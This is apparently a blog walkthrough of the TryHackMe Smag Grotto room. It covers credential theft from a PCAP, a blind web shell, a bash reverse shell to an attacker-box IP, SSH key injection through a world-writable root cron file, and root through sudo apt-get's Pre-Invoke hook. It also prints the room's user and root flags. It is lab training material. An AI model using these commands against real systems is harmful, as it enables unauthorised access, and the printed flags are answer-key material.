---
title: "TryHackMe Smag Grotto: PCAP Creds to a Cron apt-get Root"
date: 2026-12-29T13:20:00+05:30
lastmod: 2026-12-29T13:20:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-smag/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - boot2root
  - packet analysis
  - PCAP
  - virtual host
  - web shell
  - cron
  - privilege escalation
  - GTFOBins

draft: false
description: "TryHackMe Smag Grotto walkthrough: pull login creds from a PCAP, land a blind web shell on the dev vhost, then abuse a world-writable cron and sudo apt-get to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Smag Grotto |![Smag Grotto room icon](https://cdn-images.tryhackme.com/room-icons/d4071f466e055d38d5a169cae9f12b33.png)|

**Smag Grotto** is an easy standalone boot2root by jakeyee. The theme is "follow the yellow brick road": each clue points at the next, from a web page to a packet capture to a hidden virtual host to a cron job. It is a tidy chain that rewards reading carefully rather than scanning hard, and it pairs well with the [h4cked room](/post/thm-room-h4cked/), which also starts from a PCAP and finishes with a reverse shell and privilege escalation.

Every command below runs from the TryHackMe AttackBox against the target. The attack splits cleanly into recon, a credential leak in a capture, a blind command web shell, a world-writable cron backup for the user step, and a `sudo apt-get` abuse for root.

## Recon: two ports and a site under development

A service scan finds only SSH and HTTP.

```bash
  # nmap -sC -sV -Pn 10.10.x.x
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
```

The web root is a plain "Welcome to Smag!" page that says the site is "still heavily under development". `nmap`'s `http-ls` script also notes a directory index exposing `admin.php` and `login.php`, which is a strong hint that there is an admin area somewhere. A `gobuster` run against the main site surfaces the directory that matters, `/mail/`.

```bash
  # gobuster dir -u http://10.10.x.x/ -w /usr/share/wordlists/dirb/common.txt
/index.php            (Status: 200) [Size: 402]
/mail                 (Status: 301) [--> http://10.10.x.x/mail/]
```

![nmap and gobuster on Smag Grotto, with the /mail/ directory and a base64 named PCAP attachment](/img/thm-smag/01-recon.png)

## The mail app: a capture that leaks credentials

`/mail/` is an "email2web" page that renders a short thread about a network migration. One message links an attachment with a base64 filename, `aW1wb3J0YW50/dHJhY2Uy.pcap`, which decodes to `important/trace2.pcap`. The page is specific about one thing: "all attachments must be downloaded with wget." Take the hint and pull the capture with `wget`.

```bash
wget http://10.10.x.x/aW1wb3J0YW50/dHJhY2Uy.pcap -O trace2.pcap
```

The capture is tiny. Reading it with `tshark` shows a single HTTP `POST` to `/login.php` on a host the main site never mentioned, `development.smag.thm`, carrying a username and password in the body.

```bash
  # tshark -r trace2.pcap -Y "http.request.method==POST" -T fields -e http.host -e http.request.uri
development.smag.thm    /login.php

  # strings trace2.pcap | grep username
username=helpdesk&password=cH4nG3M3_****
```

Two findings fall out of one capture: a new virtual host (`development.smag.thm`) and the `helpdesk` credentials to log into it. The password is redacted here, but it is in the capture in clear text. Add the vhost to `/etc/hosts` so the name resolves to the target.

```bash
echo "10.10.x.x development.smag.thm" >> /etc/hosts
```

![The PCAP POST to the dev vhost login, the recovered helpdesk credentials, and proof that admin.php executes commands blind](/img/thm-smag/02-loot-pcap-blindrce.png)

{{< ad >}}

## Foothold: a blind command web shell

`development.smag.thm/login.php` is a simple form. The catch is the submit button: the form posts a `login` field as well as the username and password, so the request has to include `login=` or the server never authenticates the session. With that added, the login sets a valid `PHPSESSID` and `admin.php` stops redirecting back to the login page.

```bash
curl -c cookies.txt -d "username=helpdesk&password=cH4nG3M3_****&login=" \
     http://development.smag.thm/login.php
curl -b cookies.txt http://development.smag.thm/admin.php   # now returns the admin page
```

`admin.php` is literally titled "Enter a command" and posts a `command` field to itself. It runs what you send but prints nothing back, so this is a blind command execution. A timing test proves the execution is real: an injected `sleep 5` delays the response by five seconds while a control request returns instantly.

```bash
  # control request
curl -b cookies.txt --data-urlencode "command=id" --data "submit=" \
     -w "%{time_total}s\n" http://development.smag.thm/admin.php
0.004s
  # sleep 5
curl -b cookies.txt --data-urlencode "command=sleep 5" --data "submit=" \
     -w "%{time_total}s\n" http://development.smag.thm/admin.php
5.004s
```

Blind is fine for a reverse shell, since output visibility does not matter when the target connects back to you. Start a listener on the AttackBox, then post a bash reverse shell through `admin.php` with the AttackBox IP as `LHOST`.

```bash
  # on the AttackBox
rlwrap nc -lvnp 4444

  # trigger through the web shell (command field)
bash -c 'bash -i >& /dev/tcp/<ATTACKBOX_IP>/4444 0>&1'
```

The listener catches a shell as `www-data`. Looking around confirms two things that set up the rest of the box: the cron table, and a backup file with dangerous permissions.

![The www-data reverse shell, the root cron job, and the world-writable backup file it reads from](/img/thm-smag/03-foothold-www-data.png)

## User: a world-writable cron backup

`/etc/crontab` has one custom line, running every minute as root:

```bash
* * * * * root /bin/cat /opt/.backups/jake_id_rsa.pub.backup > /home/jake/.ssh/authorized_keys
```

Root copies `/opt/.backups/jake_id_rsa.pub.backup` into jake's `authorized_keys` every minute. The backup file is the weak link:

```bash
-rw-rw-rw- 1 root root 390 /opt/.backups/jake_id_rsa.pub.backup
```

It is world-writable. Anyone, including `www-data`, can overwrite it. So generate a key pair on the AttackBox, write the public half into that backup file, and wait for the cron to install it as jake's authorized key.

```bash
ssh-keygen -t rsa -f jake_key                 # on the AttackBox
  # from the www-data shell, overwrite the backup with our pubkey
wget http://<ATTACKBOX_IP>:8000/jake_key.pub -O /opt/.backups/jake_id_rsa.pub.backup
```

Within a minute the cron runs and our key lands in `/home/jake/.ssh/authorized_keys`. SSH in as jake with the private key and read the first flag. jake is also a member of `adm` and a custom `netadmin` group, which is worth noting for later.

```bash
ssh -i jake_key jake@10.10.x.x
jake@smag:~$ id
uid=1000(jake) gid=1000(jake) groups=1000(jake),4(adm),...,1001(netadmin)
jake@smag:~$ cat ~/user.txt
iusGorV7EbmxM5AuIe2w499msaSuqU3j
```

![SSH as jake using the cron-installed key, showing the group membership and the user flag](/img/thm-smag/04-jake-userflag.png)

The **user flag** is `iusGorV7EbmxM5AuIe2w499msaSuqU3j`.

## Root: sudo apt-get and APT::Update::Pre-Invoke

jake's `sudo` rights are the whole root path:

```bash
jake@smag:~$ sudo -l
User jake may run the following commands on smag:
    (ALL : ALL) NOPASSWD: /usr/bin/apt-get
```

`apt-get` as root with no password is a classic [GTFOBins](https://gtfobins.github.io/gtfobins/apt-get/) entry. The `apt-get update` command runs any command set in the `APT::Update::Pre-Invoke` option, and it runs it as root, which is exactly who is calling `apt-get` here. Point `Pre-Invoke` at a command that reads the root flag and drops it somewhere jake can read.

```bash
sudo apt-get update \
  -o APT::Update::Pre-Invoke::="id > /tmp/rootpwn; cat /root/root.txt >> /tmp/rootpwn; chmod 644 /tmp/rootpwn"
cat /tmp/rootpwn
  # uid=0(root) gid=0(root) groups=0(root)
  # uJr6zRgetaniyHVRqqL58uRasybBKz2T
```

The hook runs as `uid=0`, confirming full root. The same `Pre-Invoke` could just as easily drop a root shell or copy an SSH key into `/root/.ssh/`. The **root flag** is `uJr6zRgetaniyHVRqqL58uRasybBKz2T`.

One honest note on this box: `apt-get update` keeps retrying a leftover CD-ROM repository entry and hangs for a while before timing out. The `Pre-Invoke` hook runs first, so a backgrounded `apt-get` plus a short wait on the proof file sidesteps the stall. If you fire it a few times and a later run reports a lock on `/var/lib/apt/lists/`, an earlier `apt-get` is still stuck holding it; kill that process before trying again.

## Two takeaways

Treat a packet capture as a credential store. Any plaintext HTTP login in a `.pcap` hands you a username, a password, and often a hostname the rest of the site never advertises. Here one small capture gave all three, including the `development.smag.thm` virtual host that the foothold depended on. On a real target, the equivalent is any cleartext auth you can observe: HTTP basic auth, form posts, API tokens in query strings.

File permissions beat file ownership for privilege escalation. The backup file was owned by root and mode `666`, so its owner was irrelevant: world-writable meant a root cron would happily install an attacker-controlled key. The same logic turns a `sudo` rule like `NOPASSWD: apt-get` into root through a documented hook. When you enumerate, read what a privileged process trusts (a file it copies, a script it runs, an option it honours), not just who owns it.

Room solved 100%: 1 task, 2 answers.
